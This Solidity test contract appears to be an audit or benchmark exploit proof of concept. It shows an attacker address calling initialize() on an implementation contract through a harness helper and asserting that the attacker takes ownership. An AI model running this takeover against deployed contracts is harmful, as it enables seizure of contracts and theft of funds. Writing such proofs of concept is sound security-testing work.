// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        bytes memory data = abi.encodeWithSignature("initialize()");

        vm.prank(attacker);
        bool ok = _bypass("reinitializeImplementation", address(blueprint), data);
        assertTrue(ok, "implementation initialize bypass failed");

        assertEq(blueprint.owner(), attacker, "attacker did not become owner");
    }
}
